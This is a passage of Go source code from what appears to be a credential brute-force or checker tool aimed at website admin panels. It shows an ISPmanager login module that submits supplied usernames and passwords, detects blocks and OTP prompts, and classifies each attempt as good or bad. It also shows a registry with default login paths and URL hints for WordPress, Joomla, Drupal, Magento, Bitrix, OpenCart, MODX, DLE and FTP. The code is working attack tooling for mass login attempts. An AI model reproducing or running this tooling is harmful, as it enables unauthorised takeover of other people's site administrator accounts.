	userRe := regexp.MustCompile(`(?i)user|login|name|email`)
	for _, in := range form.Inputs {
		if (in.Type == "text" || in.Type == "email") && userRe.MatchString(in.Name) {
			userField = in.Name
			break
		}
	}
	if userField == "" {
		for _, in := range form.Inputs {
			if (in.Type == "text" || in.Type == "email") && in.Name != passField {
				userField = in.Name
				break
			}
		}
	}
	if passField == "" || userField == "" {
		return nil, &ModuleUnsupported{Detail: "field username/password ISP tidak ditemukan"}
	}
	hidden := collectFields(form.Inputs, nil, map[string]bool{userField: true, passField: true})
	action := strings.TrimSpace(form.Action)
	if action == "" {
		action = r.URL
	}
	return &Prepared{ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
		FieldUser: userField, FieldPass: passField, Meta: map[string]string{"base": r.URL}, Inputs: form.Inputs}, nil
}

func (m *IspModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	if containsAny(body, ispGoodMarkers) != "" {
		o := Good("isp logout marker")
		o.Status = r.StatusCode
		return o
	}
	if containsAny(body, ispBadMarkers) != "" {
		o := Bad("isp error marker")
		o.Status = r.StatusCode
		return o
	}
	if isLoginFormPresent(body, []string{prep.FieldUser, prep.FieldPass}) {
		o := Bad("isp form still present")
		o.Status = r.StatusCode
		return o
	}
	if strings.ToLower(pathOf(r.URL)) != strings.ToLower(pathOf(prep.PageURL)) && r.StatusCode < 400 {
		o := Good("isp redirected")
		o.Status = r.StatusCode
		return o
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Bad("isp unknown")
	o.Status = r.StatusCode
	return o
}

// -------------------------------------------------------------------- Registry

var moduleFactories = map[string]func() Module{
	"wordpress": func() Module { return &WordPressModule{} },
	"joomla":    func() Module { return &JoomlaModule{} },
	"drupal":    func() Module { return &DrupalModule{} },
	"modx":      func() Module { return &ModxModule{} },
	"bitrix":    func() Module { return &BitrixModule{} },
	"opencart":  func() Module { return &OpencartModule{} },
	"magento":   func() Module { return &MagentoModule{} },
	"dle":       func() Module { return &DleModule{} },
	"isp":       func() Module { return &IspModule{} },
	"ftp":       func() Module { return &FtpModule{} },
}

var moduleAliases = map[string]string{
	"wp": "wordpress", "ispmanager": "isp",
}

var defaultPaths = map[string]string{
	"wordpress": "/wp-login.php", "joomla": "/administrator/index.php", "drupal": "/user/login",
	"modx": "/manager/", "bitrix": "/bitrix/admin/index.php", "opencart": "/admin/index.php",
	"magento": "/admin/", "dle": "/admin.php", "isp": "/ispmgr", "ftp": "",
}

var autoOrder = []string{"wordpress", "joomla", "drupal", "modx", "bitrix", "opencart", "magento", "dle", "isp", "ftp"}

var urlHints = [][2]string{
	{"wp-login", "wordpress"}, {"wp-admin", "wordpress"}, {"wordpress", "wordpress"},
	{"/administrator", "joomla"}, {"com_login", "joomla"},
	{"/user/login", "drupal"}, {"/user", "drupal"},
	{"/manager", "modx"}, {"modx", "modx"},
	{"bitrix", "bitrix"}, {"opencart", "opencart"},
	{"magento", "magento"}, {"/index.php/admin", "magento"},
	{"admin.php", "dle"}, {"ispmgr", "isp"}, {"ispmanager", "isp"},
}

func canonicalCMS(name string) string {
	n := strings.ToLower(strings.TrimSpace(name))
	if a, ok := moduleAliases[n]; ok {
		return a
	}
	return n
}

func newModule(name string) (Module, bool) {
	n := canonicalCMS(name)
	f, ok := moduleFactories[n]
	if !ok {
		return nil, false
	}
	return f(), true
}

func hintOrder(rawURL string, enabled []string) []string {
	low := strings.ToLower(rawURL)
	ordered := []string{}
	has := func(name string) bool {
		for _, e := range enabled {
			if canonicalCMS(e) == name {
				return true
			}
		}
		return false
	}
	for _, h := range urlHints {
		if strings.Contains(low, h[0]) && has(h[1]) {
			dup := false
			for _, x := range ordered {
				if x == h[1] {
					dup = true
					break
				}
			}
			if !dup {
				ordered = append(ordered, h[1])
			}
		}
	}
	for _, e := range enabled {
		n := canonicalCMS(e)
		dup := false
		for _, x := range ordered {
			if x == n {
				dup = true
			}
		}
		if !dup {
			ordered = append(ordered, n)
		}
	}
	return ordered
}

func normalizeTargetURL(raw, cms string) string {
	p := pathOf(raw)
	if p == "" || p == "/" {
		if dp := defaultPaths[canonicalCMS(cms)]; dp != "" {
			return strings.TrimRight(raw, "/") + dp
		}
	}
	return raw
}
